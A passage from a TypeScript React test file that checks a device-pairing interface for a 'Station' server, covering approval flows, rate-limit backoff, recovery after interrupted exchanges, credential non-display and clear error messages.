    };
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests/request-person/confirm')
        return response({ error: 'approval_requires_operator' }, 403);
      if (path === '/api/pairing/requests')
        return response({ requests: [request] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      return response({ error: 'unexpected' }, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'approver-credential'}
        onCancel={vi.fn()}
      />,
    );
    expect(await screen.findByText(/Laptop browser asks for/)).toBeTruthy();
    fireEvent.click(
      screen.getByRole('checkbox', { name: /Recognize this device as/ }),
    );
    enterMatchNumber();
    fireEvent.click(screen.getByRole('button', { name: 'Approve' }));
    expect(
      await screen.findByText(
        'Approving “Laptop browser” needs a trusted Station session. Run this on the Station: station environment access approve request-person --scope=orchestration:read,orchestration:operate,terminal:operate --bind-person. It asks for the number the device shows.',
      ),
    ).toBeTruthy();
  });

  test('shows server-verified tailnet provenance in the host inbox', async () => {
    const request = {
      requestId: 'request-tailnet',
      offerId: 'offer-tailnet',
      deviceName: 'Laptop browser',
      scope: 'station:interactive',
      createdAt: Date.now(),
      expiresAt: Date.now() + 60_000,
      source: 'tailnet',
      requester: {
        provider: 'tailscale-serve',
        login: 'casey@example.test',
        displayName: 'Casey',
      },
      status: 'pending',
    };
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests')
        return response({ requests: [request] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      return response({ error: 'unexpected' }, 500);
    });

    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );

    expect(await screen.findByText('Laptop browser')).toBeTruthy();
    expect(screen.getByText('Verified by Tailscale · Casey')).toBeTruthy();
    expect(screen.getByText('casey@example.test')).toBeTruthy();
  });

  function directPairingFetch(
    onExchange: (
      attempt: number,
      signal?: AbortSignal | null,
    ) => Response | Promise<Response>,
  ) {
    let attempt = 0;
    return mockRequesterFetch().mockImplementation(async (input, init) => {
      const path = new URL(String(input)).pathname;
      if (!path.endsWith('/exchange')) {
        return response(
          {
            environmentId: 'environment-direct',
            offerId: 'offer-direct',
            proof: 'proof-direct',
            requestId: 'request-direct',
            expiresAt: Date.now() + 300_000,
          },
          202,
        );
      }
      attempt += 1;
      return onExchange(attempt, init?.signal);
    });
  }

  const PAIRED_RESPONSE = () =>
    response({
      environmentId: 'environment-direct',
      device: {
        id: 'device-direct',
        name: 'Pixel 10 Pro XL',
        scope: 'station:interactive',
        createdAt: Date.now(),
        revokedAt: null,
      },
      delivery: 'browser-cookie',
    });

  function renderDirectJoin(onPaired = vi.fn()) {
    const view = render(
      <JoinDevicePairingPanel
        initialMode="direct"
        onPaired={onPaired}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
    return { view, onPaired };
  }

  async function tick(ms: number) {
    await act(async () => {
      // IDB completion is a task boundary, not a timer or a microtask.
      for (let task = 0; task < 20; task += 1) await nextTask();
      await vi.advanceTimersByTimeAsync(ms);
      for (let task = 0; task < 20; task += 1) await nextTask();
    });
  }

  test('an added address negotiates cookie delivery only once while waiting for approval', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    const deliveries: string[] = [];
    const onPaired = vi.fn();
    mockRequesterFetch().mockImplementation(async (url, init) => {
      if (!String(url).endsWith('/exchange'))
        return response(
          {
            status: 'pending',
            offerId: 'offer',
            requestId: 'request',
            expiresAt: Date.now() + 300_000,
          },
          202,
        );
      const { delivery } = JSON.parse(String(init?.body));
      deliveries.push(delivery ?? 'bearer');
      if (delivery) return response({ error: 'origin_forbidden' }, 403);
      if (deliveries.length === 2)
        return response({ error: 'request_not_confirmed' }, 409);
      return response({
        environmentId: 'environment',
        device: { id: 'device' },
        credential: 'paired',
      });
    });
    render(
      <JoinDevicePairingPanel
        layout="card"
        initialMode="manual"
        initialManualEndpoint={location.origin}
        initialManualCode="ABCDE12345"
        onPaired={onPaired}
        onCancel={vi.fn()}
      />,
    );
    await tick(600);
    fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
    await tick(600);
    await tick(600);
    await tick(1000);
    expect(onPaired).toHaveBeenCalledOnce();
    expect(deliveries).toEqual(['browser-cookie', 'bearer', 'bearer']);
  });

  test('returning after a code expires clears it without claiming approval was missing', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    const hidden = vi.spyOn(document, 'hidden', 'get').mockReturnValue(false);
    const requests = mockRequesterFetch().mockImplementation(async (url) => {
      if (String(url).endsWith('/exchange'))
        return response({ error: 'request_not_confirmed' }, 409);
      return response(
        {
          status: 'pending',
          requestId: 'request',
          offerId: 'offer',
          expiresAt: Date.now() + 27000,
        },
        202,
      );
    });
    render(
      <JoinDevicePairingPanel
        layout="card"
        initialMode="manual"
        initialManualEndpoint={location.origin}
        initialManualCode="ABCDE12345"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    await tick(600);
    fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
    await tick(600);
    await tick(600);
    expect(screen.getByText(/Expires in 2[5-7]s/)).toBeTruthy();
    hidden.mockReturnValue(true);
    await tick(30000);
    hidden.mockReturnValue(false);
    document.dispatchEvent(new Event('visibilitychange'));
    await tick(10);
    expect(screen.getByRole('alert').textContent).toContain(
      'expired before pairing finished',
    );
    const code = screen.getByLabelText<HTMLInputElement>('Pairing code');
    expect(code.value).toBe('');
    expect(
      screen.getByRole('button', { name: 'Connect' }).hasAttribute('disabled'),
    ).toBe(true);
    fireEvent.change(code, { target: { value: 'FGHJK67890' } });
    expect(screen.queryByRole('alert')).toBeNull();
    expect(requests).toHaveBeenCalledTimes(2);
  });

  test('a suspended approval check waits for a visible online page and resumes once', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    const hidden = vi.spyOn(document, 'hidden', 'get').mockReturnValue(false);
    const online = vi.spyOn(navigator, 'onLine', 'get').mockReturnValue(true);
    let exchanges = 0;
    directPairingFetch((attempt) => {
      exchanges = attempt;
      return attempt === 1
        ? response({ error: 'request_not_confirmed' }, 409)
        : PAIRED_RESPONSE();
    });
    const { onPaired } = renderDirectJoin();
    await tick(600);
    await tick(600);
    expect(exchanges).toBe(1);
    hidden.mockReturnValue(true);
    document.dispatchEvent(new Event('visibilitychange'));
    await tick(120_000);
    expect(exchanges).toBe(1);
    online.mockReturnValue(false);
    hidden.mockReturnValue(false);
    document.dispatchEvent(new Event('visibilitychange'));
    await tick(5000);
    expect(exchanges).toBe(1);
    online.mockReturnValue(true);
    window.dispatchEvent(new Event('online'));
    await tick(10);
    expect(exchanges).toBe(2);
    expect(onPaired).toHaveBeenCalledOnce();
  });

  test('a code card restores a held attempt and clears the old code only after review', async () => {
    const pending: PendingPairingExchange = {
      endpoint: location.origin,
      offerId: 'old-offer',
      proof: 'ABCDE12345',
      requestId: 'old-request',
      expiresAt: Date.now() + 60_000,
      browserSession: true,
      requestKind: 'code',
    };
    expect(await claimPendingPairingExchange(pending)).toBe('claimed');
    const requests = mockRequesterFetch();
    render(
      <JoinDevicePairingPanel
        layout="card"
        initialMode="manual"
        initialManualEndpoint={location.origin}
        initialManualCode={pending.proof}
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    const alert = await screen.findByRole('alert');
    expect(
      within(alert).getByRole('heading', { name: 'Pairing interrupted' }),
    ).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Close' })).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: 'Use a new code' }));
    expect(
      (await screen.findByLabelText<HTMLInputElement>('Pairing code')).value,
    ).toBe('');
    expect((await restoreHeldPairingExchanges()).held).toEqual([]);
    expect(requests).not.toHaveBeenCalled();
  });

  /**
   * Backgrounding the app is not a pairing failure. Android suspends the
   * webview, the in-flight exchange dies with a network error carrying no HTTP
   * status, and the panel used to discard the pending request outright — so the
   * host could approve and the phone would still come back to "Pairing failed.
   * Check the code and try again." with nothing left to resume.
   */
  test('holds a dropped exchange instead of replaying a one-time proof', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    directPairingFetch((attempt) => {
      // A suspended webview cannot complete a request: fetch rejects, and the
      // rejection carries no status at all.
      if (attempt === 1) throw new TypeError('Failed to fetch');
      return PAIRED_RESPONSE();
    });
    const { view, onPaired } = renderDirectJoin();

    // The exchange timer is only scheduled once the access request resolves,
    // so reaching the first exchange takes two hops.
    await tick(600);
    await tick(600);
    expect(
      screen.queryByText('Couldn’t connect. Check the code and try again.'),
    ).toBeNull();
    expect(screen.getByText('Pairing interrupted')).toBeTruthy();

    await tick(1_000);
    expect(onPaired).not.toHaveBeenCalled();
    view.unmount();
  });

  test('foregrounding cannot replay an uncertain exchange', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    let exchanges = 0;
    directPairingFetch((attempt) => {
      exchanges = attempt;
      if (attempt === 1) throw new TypeError('Failed to fetch');
      return PAIRED_RESPONSE();
    });
    const { view, onPaired } = renderDirectJoin();
    await tick(600);
    await tick(600);
    expect(exchanges).toBe(1);

    // Long enough to clear the minimum gap between attempts, still well short
    // of the retry the failure scheduled.
    await act(async () => {
      vi.setSystemTime(Date.now() + 30_000);
      window.dispatchEvent(new Event('focus'));
      await vi.advanceTimersByTimeAsync(10);
    });
    expect(onPaired).not.toHaveBeenCalled();
    view.unmount();
  });

  /**
   * The Station allows 90 exchanges per five minutes. Treating the rate limit
   * as fatal would strand a pairing the host is perfectly willing to approve —
   * the same dead end this polling exists to avoid.
   */
  test('backs off a rate limit instead of failing the pairing', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    directPairingFetch((attempt) =>
      attempt === 1
        ? response({ error: 'rate_limited' }, 429)
        : PAIRED_RESPONSE(),
    );
    const { view, onPaired } = renderDirectJoin();
    await tick(600);
    await tick(600);
    expect(
      screen.queryByText('Couldn’t connect. Check the code and try again.'),
    ).toBeNull();

    await tick(11_000);
    expect(onPaired).toHaveBeenCalledTimes(1);
    view.unmount();
  });

  /**
   * A burst of focus/visibility events must not become a burst of requests —
   * that is what would trip the rate limit above.
   */
  test('does not start a second exchange while one is in flight', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    const held = deferred<Response>();
    let exchanges = 0;
    directPairingFetch((attempt) => {
      exchanges = attempt;
      return held.promise;
    });
    const { view } = renderDirectJoin();
    await tick(600);
    await tick(600);
    expect(exchanges).toBe(1);

    await act(async () => {
      for (let i = 0; i < 8; i += 1) {
        window.dispatchEvent(new Event('focus'));
        window.dispatchEvent(new Event('online'));
      }
      await vi.advanceTimersByTimeAsync(3_000);
    });
    expect(exchanges).toBe(1);

    await act(async () => {
      held.resolve(PAIRED_RESPONSE());
      await held.promise;
    });
    view.unmount();
  });

  /**
   * Retrying a transport failure must not become retrying everything: a fault
   * in our own handling still has to surface rather than wait out the clock.
   */
  /**
   * A dropped connection leaves fetch pending with nothing to reject it, so
   * without a request timeout the panel would wait on an answer that never
   * comes.
   */
  test('holds an exchange timeout instead of replaying the proof', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    let exchanges = 0;
    directPairingFetch((attempt, signal) => {
      exchanges = attempt;
      // Model a dropped connection the way fetch does: pending until aborted.
      if (attempt === 1) {
        return new Promise<Response>((_resolve, reject) => {
          signal?.addEventListener('abort', () =>
            reject(signal.reason ?? new Error('aborted')),
          );
        });
      }
      return PAIRED_RESPONSE();
    });
    const { view, onPaired } = renderDirectJoin();
    await tick(600);
    await tick(600);
    expect(exchanges).toBe(1);

    // Past the 20s request timeout, plus the retry it schedules.
    await tick(22_000);
    expect(onPaired).not.toHaveBeenCalled();
    view.unmount();
  });

  /**
   * The concurrency guard alone is not enough: non-overlapping requests can
   * still exceed what the Station will accept. It allows 90 exchanges per five
   * minutes, and a device held in a focus/resume loop must stay inside that
   * budget or the rate limiter ends a pairing the host would have approved.
   */
  test('stays inside the server request budget under a storm of foreground events', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    let exchanges = 0;
    directPairingFetch((attempt) => {
      exchanges = attempt;
      // The host has not approved yet — the ordinary waiting case.
      return response({ error: 'request_not_confirmed' }, 409);
    });
    const { view } = renderDirectJoin();
    await tick(600);
    await tick(600);

    // Five minutes of a device relentlessly regaining focus. The cadence is
    // deliberately longer than any retry delay the panel schedules: events
    // faster than that merely keep pushing the timer back, so they are the
    // easy case, not the worst one.
    for (let elapsed = 0; elapsed < 300_000; elapsed += 1_000) {
      await act(async () => {
        window.dispatchEvent(new Event('focus'));
        window.dispatchEvent(new Event('online'));
        document.dispatchEvent(new Event('visibilitychange'));
        await vi.advanceTimersByTimeAsync(1_000);
      });
    }
    expect(exchanges).toBeLessThanOrEqual(90);
    view.unmount();
  });

  test('a foreground event cannot shorten the rate-limit backoff', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    let exchanges = 0;
    directPairingFetch((attempt) => {
      exchanges = attempt;
      return response({ error: 'rate_limited' }, 429);
    });
    const { view } = renderDirectJoin();
    await tick(600);
    await tick(600);
    expect(exchanges).toBe(1);

    // Resume repeatedly inside the 10s backoff, at a cadence longer than the
    // panel's own retry delay so a foreground event genuinely gets the chance
    // to fire an attempt early.
    for (let elapsed = 0; elapsed < 9_000; elapsed += 1_000) {
      await act(async () => {
        window.dispatchEvent(new Event('focus'));
        await vi.advanceTimersByTimeAsync(1_000);
      });
    }
    expect(exchanges).toBe(1);
    view.unmount();
  });

  test('keeps transport uncertainty visible until explicit review', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    directPairingFetch((attempt) => {
      if (attempt === 1) throw new TypeError('Failed to fetch');
      // Reachable again, just not approved yet.
      return response({ error: 'request_not_confirmed' }, 409);
    });
    const { view } = renderDirectJoin();
    await tick(600);
    await tick(600);
    expect(screen.getByText('Pairing interrupted')).toBeTruthy();

    await tick(30_000);
    expect(screen.getByText('Pairing interrupted')).toBeTruthy();
    view.unmount();
  });

  /**
   * A fault in the caller's own handling is not a reason to keep polling a
   * request the Station has already spent — and must not vanish silently.
   */
  test('reports a failure to store the connection instead of polling on', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    let exchanges = 0;
    directPairingFetch((attempt) => {
      exchanges = attempt;
      return PAIRED_RESPONSE();
    });
    const onPaired = vi.fn(() => {
      throw new Error('storage unavailable');
    });
    const { view } = renderDirectJoin(onPaired);
    await tick(600);
    await tick(600);
    expect(screen.getByText('Pairing interrupted')).toBeTruthy();

    await tick(30_000);
    expect(exchanges).toBe(1);
    view.unmount();
  });

  test('Connect again recovers an unsaved approval with a fresh request, without removing it on the computer', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    let saves = 0;
    let requests = 0;
    // A real Station issues a new request id per request; reusing one would
    // (correctly) read as the already-spent request.
    const fetchSpy = mockRequesterFetch().mockImplementation(async (input) => {
      if (String(input).endsWith('/exchange')) return PAIRED_RESPONSE();
      requests += 1;
      return response(
        {
          environmentId: 'environment-direct',
          offerId: `offer-${requests}`,
          proof: `proof-${requests}`,
          requestId: `request-${requests}`,
          expiresAt: Date.now() + 300_000,
        },
        202,
      );
    });
    const onPaired = vi.fn(() => {
      saves += 1;
      if (saves === 1) throw new Error('storage unavailable');
    });
    const { view } = renderDirectJoin(onPaired);
    await tick(600);
    await tick(600);
    expect(screen.getByText('Pairing interrupted')).toBeTruthy();
    expect(document.body.textContent).not.toMatch(/revoke (that|any) access/);
    const requestsBefore = fetchSpy.mock.calls.filter(
      ([input]) => !String(input).endsWith('/exchange'),
    ).length;

    fireEvent.click(screen.getByRole('button', { name: 'Connect again' }));
    await tick(600);
    await tick(600);

    // A fresh request went out (the same client instance, so the Station's
    // approval supersedes the unsaved grant) and this time it was saved.
    expect(
      fetchSpy.mock.calls.filter(
        ([input]) => !String(input).endsWith('/exchange'),
      ).length,
    ).toBe(requestsBefore + 1);
    const bodies = fetchSpy.mock.calls
      .filter(([input]) => !String(input).endsWith('/exchange'))
      .map(([, init]) => JSON.parse(String(init?.body)).clientInstanceId);
    expect(new Set(bodies).size).toBe(1);
    expect(onPaired).toHaveBeenCalledTimes(2);
    expect(screen.queryByText('Pairing interrupted')).toBeNull();
    view.unmount();
  });

  test('still fails loudly on a malformed success response', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    directPairingFetch(
      () =>
        new Response('not json', {
          status: 200,
          headers: { 'Content-Type': 'application/json' },
        }),
    );
    const { view } = renderDirectJoin();
    await tick(600);
    await tick(600);
    expect(screen.getByText('Pairing interrupted')).toBeTruthy();
    view.unmount();
  });

  test('still reports a genuine server-side failure', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    directPairingFetch(() => response({ error: 'invalid_offer' }, 400));
    const { view } = renderDirectJoin();
    await tick(600);
    await tick(600);
    expect(screen.getByText('Pairing interrupted')).toBeTruthy();
    view.unmount();
  });

  test('ignores an older refresh that completes after a newer inbox snapshot', async () => {
    vi.useFakeTimers({
      toFake: [
        'Date',
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
      ],
    });
    const staleRequests = deferred<Response>();
    let requestReads = 0;
    const oldRequest = {
      requestId: 'request-old',
      offerId: 'offer-old',
      deviceName: 'Old request',
      scope: 'station:interactive',
      createdAt: Date.now(),
      expiresAt: Date.now() + 60_000,
      source: 'same-origin',
      status: 'pending',
    };
    const newRequest = {
      ...oldRequest,
      requestId: 'request-new',
      offerId: 'offer-new',
      deviceName: 'New request',
    };
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests') {
        requestReads += 1;
        return requestReads === 1
          ? staleRequests.promise
          : response({ requests: [newRequest] });
      }
      if (path === '/api/pairing/devices') return response({ devices: [] });
      return response({ error: 'unexpected' }, 500);
    });

    const view = render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );

    await act(async () => {
      await vi.advanceTimersByTimeAsync(1_000);
    });
    expect(screen.getByText('New request')).toBeTruthy();

    await act(async () => {
      staleRequests.resolve(response({ requests: [oldRequest] }));
      await staleRequests.promise;
      await Promise.resolve();
    });
    expect(screen.queryByText('Old request')).toBeNull();
    expect(screen.getByText('New request')).toBeTruthy();
    view.unmount();
  });

  test('tracks simultaneous host actions independently per request', async () => {
    const firstAction = deferred<Response>();
    const secondAction = deferred<Response>();
    const requests = ['First request', 'Second request'].map(
      (deviceName, index) => ({
        requestId: `request-${index + 1}`,
        offerId: `offer-${index + 1}`,
        deviceName,
        scope: 'station:interactive',
        createdAt: Date.now(),
        expiresAt: Date.now() + 60_000,
        source: 'same-origin',
        status: 'pending',
      }),
    );
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests') return response({ requests });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      if (init?.method === 'DELETE' && path.endsWith('/request-1')) {
        return firstAction.promise;
      }
      if (init?.method === 'DELETE' && path.endsWith('/request-2')) {
        return secondAction.promise;
      }
      return response({ error: 'unexpected' }, 500);
    });

    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.public.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    expect(await screen.findByText('First request')).toBeTruthy();
    const initialButtons = screen.getAllByRole('button', { name: 'Deny' });
    fireEvent.click(initialButtons[0]!);
    fireEvent.click(initialButtons[1]!);
    expect(
      screen
        .getAllByRole('button', { name: 'Deny' })
        .every((button) => (button as HTMLButtonElement).disabled),
    ).toBe(true);

    await act(async () => {
      firstAction.resolve(response({ ...requests[0], status: 'denied' }));
      await firstAction.promise;
    });
    await waitFor(() => {
      const buttons = screen.getAllByRole('button', { name: 'Deny' });
      expect((buttons[0] as HTMLButtonElement).disabled).toBe(false);
      expect((buttons[1] as HTMLButtonElement).disabled).toBe(true);
    });

    await act(async () => {
      secondAction.resolve(response({ ...requests[1], status: 'denied' }));
      await secondAction.promise;
    });
    await waitFor(() =>
      expect(
        screen
          .getAllByRole('button', { name: 'Deny' })
          .every((button) => !(button as HTMLButtonElement).disabled),
      ).toBe(true),
    );
  });

  test('manual device flow exchanges only after a request and never renders the credential', async () => {
    const credential = 'issued-device-credential-that-must-not-render';
    mockRequesterFetch()
      .mockResolvedValueOnce(
        response({
          requestId: 'request-1',
          offerId: 'offer-1',
          deviceName: 'This browser',
          scope: 'station:interactive',
          createdAt: Date.now(),
          status: 'pending',
        }),
      )
      .mockResolvedValueOnce(
        response({
          environmentId: 'environment-1',
          device: {
            id: 'device-1',
            name: 'This browser',
            scope: 'station:interactive',
            createdAt: Date.now(),
            revokedAt: null,
          },
          credential,
        }),
      );
    const onPaired = vi.fn();
    installCamera();
    render(<JoinDevicePairingPanel onPaired={onPaired} onCancel={vi.fn()} />);

    fireEvent.click(
      screen.getByRole('button', { name: 'Enter a pairing code' }),
    );
    fireEvent.change(screen.getByLabelText('Station server address'), {
      target: { value: 'https://station.example.test' },
    });
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });
    await connectWhenReady();

    expect(
      // station#3849: the shared map distinguishes the code wait from the
      // direct one, which this panel used to word identically.
      await screen.findByText(
        'Waiting for the code to be approved on this Station…',
      ),
    ).toBeTruthy();
    await waitFor(() => expect(onPaired).toHaveBeenCalledOnce(), {
      timeout: 2_000,
    });
    expect(onPaired).toHaveBeenCalledWith(
      expect.objectContaining({
        endpoint: 'https://station.example.test',
        credential,
      }),
    );
    expect(document.body.textContent).not.toContain(credential);
  });

  test('a code request with a wrong matching number requires a fresh pairing code', async () => {
    const fetchMock = mockRequesterFetch()
      .mockResolvedValueOnce(
        response({
          requestId: 'request-code',
          offerId: 'offer-code',
          deviceName: 'This browser',
          scope: 'station:interactive',
          createdAt: Date.now(),
          expiresAt: Date.now() + 60_000,
          status: 'pending',
        }),
      )
      .mockResolvedValueOnce(
        response({ error: 'request_denied', reason: 'match_mismatch' }, 403),
      );
    const onPaired = vi.fn();
    render(
      <JoinDevicePairingPanel
        initialMode="manual"
        initialManualEndpoint="https://station.example.test"
        onPaired={onPaired}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });
    await connectWhenReady();

    expect(await screen.findByText('Number didn’t match')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: 'Enter a new code' }));

    expect(screen.getByLabelText('Pairing code')).toHaveProperty('value', '');
    expect(screen.getByLabelText('Station server address')).toHaveProperty(
      'value',
      'https://station.example.test',
    );
    expect(onPaired).not.toHaveBeenCalled();
    expect(fetchMock).toHaveBeenCalledTimes(2);
  });

  test('a bare host address is paired over an https endpoint', async () => {
    const fetchMock = mockRequesterFetch()
      .mockResolvedValueOnce(
        response({
          requestId: 'request-bare',
          offerId: 'offer-bare',
          deviceName: 'This browser',
          scope: 'station:interactive',
          createdAt: Date.now(),
          status: 'pending',
        }),
      )
      .mockResolvedValueOnce(
        response({
          environmentId: 'environment-bare',
          device: {
            id: 'device-bare',
            name: 'This browser',
            scope: 'station:interactive',
            createdAt: Date.now(),
            revokedAt: null,
          },
          credential: 'bare-credential',
        }),
      );
    const onPaired = vi.fn();
    installCamera();
    render(<JoinDevicePairingPanel onPaired={onPaired} onCancel={vi.fn()} />);

    fireEvent.click(
      screen.getByRole('button', { name: 'Enter a pairing code' }),
    );
    fireEvent.change(screen.getByLabelText('Station server address'), {
      target: { value: 'station.bare.test' },
    });
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });
    await connectWhenReady();

    await waitFor(() => expect(onPaired).toHaveBeenCalledOnce(), {
      timeout: 2_000,
    });
    expect(onPaired).toHaveBeenCalledWith(
      expect.objectContaining({ endpoint: 'https://station.bare.test' }),
    );
    const requestUrl = String(fetchMock.mock.calls[0]?.[0]);
    expect(requestUrl.startsWith('https://station.bare.test/')).toBe(true);
  });

  // station#3158 — the scan and manual-entry paths both used to answer every
  // host refusal with one sentence ("invalid, expired, or already used" /
  // "server address or manual code is not valid"), so the two commonest
  // refusals — which have opposite remedies — read identically on the screen.
  async function scanAndRequest(status: number, code: string) {
    mockRequesterFetch().mockResolvedValue(response({ error: code }, status));
    render(
      <JoinDevicePairingPanel
        initialPairingPayload={encodeDevicePairingPayload({
          protocolVersion: 1,
          environmentId: 'environment-refused',
          offerId: 'offer-refused',
          challenge: 'challenge-refused',
          manualCode: 'ABCDE12345',
          endpoint: 'https://station.example.ts.net',
          scope: 'orchestration:read',
          expiresAt: Date.now() + 60_000,
        })}
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
    return (await screen.findByRole('alert')).textContent ?? '';
  }

  test('a code refused for a conflicting account points to sign-out', async () => {
    expect(await scanAndRequest(403, 'account_identity_conflict')).toBe(
      "An account is signed in here that doesn't belong to this device. Sign out of it, then try again.",
    );
    expect(
      screen.queryByRole('button', { name: 'Sign out on this device' }),
    ).toBeNull();
  });

  test('a scanned code the Station says expired tells the user to get a new one', async () => {
    const message = await scanAndRequest(410, 'offer_expired');

    expect(message).toContain('expired');
    expect(message).toContain('Create a new code on the Station');
    // The remedy for an expired code is not the remedy for a claimed one, so
    // the message must not hedge across both.
    expect(message).not.toContain('already been claimed');
  });

  test('a scanned code another device already claimed says so, not that it expired', async () => {
    const message = await scanAndRequest(409, 'offer_unavailable');

    expect(message).toContain('already been claimed by another device');
    expect(message).not.toContain('expired');
  });

  test('manual entry reports the Station’s own refusal instead of blaming the address', async () => {
    mockRequesterFetch().mockResolvedValue(
      response({ error: 'offer_expired' }, 410),
    );
    installCamera();
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);

    fireEvent.click(
      screen.getByRole('button', { name: 'Enter a pairing code' }),
    );
    fireEvent.change(screen.getByLabelText('Station server address'), {
      target: { value: 'https://station.example.test' },
    });
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });
    await connectWhenReady();

    const message = (await screen.findByRole('alert')).textContent ?? '';
    expect(message).toContain('expired');
    // The address parsed and the code was well-formed; neither is at fault.
    expect(message).not.toContain('address');
  });

  test('an unparseable address is blamed on the address, and nothing is sent', async () => {
    // The other half of the test above, and the one the hoisted parse exists
    // for. Deleting the early-parse block kept every test green while a
    // genuinely malformed address reported "This Station refused the pairing
    // request" — a false statement about a Station that was never contacted
    // (station#3158 review).
    const fetchSpy = vi.spyOn(globalThis, 'fetch');
    installCamera();
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);

    fireEvent.click(
      screen.getByRole('button', { name: 'Enter a pairing code' }),
    );
    fireEvent.change(screen.getByLabelText('Station server address'), {
      target: { value: 'not a url at all' },
    });
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });
    await connectWhenReady();

    expect((await screen.findByRole('alert')).textContent).toBe(
      'Enter a Station address, like https://station.example.ts.net.',
    );
    // Nothing was contacted, so nothing may be claimed about a Station.
    expect(fetchSpy).not.toHaveBeenCalled();
  });

  test('manual HTTP entry requires an explicit exception for the exact origin', async () => {
    installCamera();
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);
    fireEvent.click(
      screen.getByRole('button', { name: 'Enter a pairing code' }),
    );
    const address = screen.getByLabelText('Station server address');
    const hint = /Messages sent this way are not encrypted/i;
    // Connect stays disabled until both fields are filled.
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });

    fireEvent.change(address, { target: { value: 'http://192.168.1.9:3141' } });
    expect(await screen.findByText(hint)).toBeTruthy();
    const request = screen.getByRole('button', { name: 'Connect' });
    expect(request.hasAttribute('disabled')).toBe(true);
    fireEvent.click(
      screen.getByRole('checkbox', {
        name: 'Allow an unencrypted connection',
      }),
    );
    await waitFor(() => expect(request.hasAttribute('disabled')).toBe(false));
    fireEvent.change(address, { target: { value: 'http://192.168.1.9:3142' } });
    expect(request.hasAttribute('disabled')).toBe(true);
